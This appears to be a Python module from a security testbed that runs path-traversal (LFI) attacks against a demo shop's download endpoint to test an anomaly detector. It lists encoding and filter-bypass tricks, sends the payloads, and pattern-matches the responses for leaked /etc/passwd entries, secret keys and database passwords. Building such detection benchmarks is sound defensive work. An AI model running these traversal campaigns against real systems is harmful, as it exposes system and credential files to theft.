"""Path traversal / LFI - OWASP A01, CWE-22, MITRE T1083. (Zero-day family.)

Path traversal uses ``../`` sequences to escape the web root and read files the
application never meant to serve (``/etc/passwd``, config files, ...). Against
the AEGIS Shop it targets ``GET /download?file=``; a successful leak returns a
fake ``/etc/passwd`` containing ``root:x:0:0``.

This family is deliberately **held out of the supervised training set**
(:data:`aegis.core.taxonomy.HTTP_ZERO_DAY_ATTACKS`): it is used to measure how
the system copes with an attack type it has never been trained on - the
anomaly detector, not the classifier, must catch it.

Payloads combine the SecLists LFI list with generated variants: ``../`` at
depths 1-8, URL-encoded (``..%2f``, ``%2e%2e%2f``), double-encoded
(``%252e``), the ``....//`` filter-bypass trick, Windows backslashes, absolute
paths and ``%00`` null-byte truncation.
"""
from __future__ import annotations

import re
from typing import Any

from aegis.attacks import payloads as pl
from aegis.attacks.common import (
    DEFAULT_TARGET, AttackConfig, AttackResult, Shot, enc, enc_raw, run_http_attack,
)

FAMILY = "path_traversal"

# A leaked fake /etc/passwd / Windows win.ini is the proof the traversal worked.
_LEAK_RE = re.compile(r"root:.*?:0:0|\[extensions\]|\[fonts\]|for 16-bit app support|"
                      r"daemon:x:|SECRET_KEY|DB_PASSWORD", re.IGNORECASE)


def _classify(result: AttackResult, shot: Shot, status: int, headers: Any, text: str, elapsed: float) -> None:
    if _LEAK_RE.search(text):
        result.successes += 1
        leaked = result.details.setdefault("leaked_files", [])
        payload = shot.meta.get("payload", "")
        if payload and payload not in leaked and len(leaked) < 25:
            leaked.append(payload)


def _plan(cfg: AttackConfig):
    items = pl.build_traversal_payloads(cfg.payload_shard or 0, cfg.n_shards, cfg.seed)

    async def gen():
        while items:
            for payload, raw in items:
                value = enc_raw(payload) if raw else enc(payload)
                yield Shot("GET", f"/download?file={value}", meta={"payload": payload})
            if cfg.duration is None:
                break
    return gen()


async def run(target: str = DEFAULT_TARGET, **kwargs: Any) -> AttackResult:
    """Run a path-traversal campaign against ``target`` (loopback only)."""
    variant = str(kwargs.get("variant") or "default")
    kwargs["variant"] = variant
    return await run_http_attack(
        "traversal", FAMILY, target, kwargs,
        variant=variant, rate=6.0, concurrency=4, src_n=2,
        plan_factory=_plan, classify=_classify,
    )
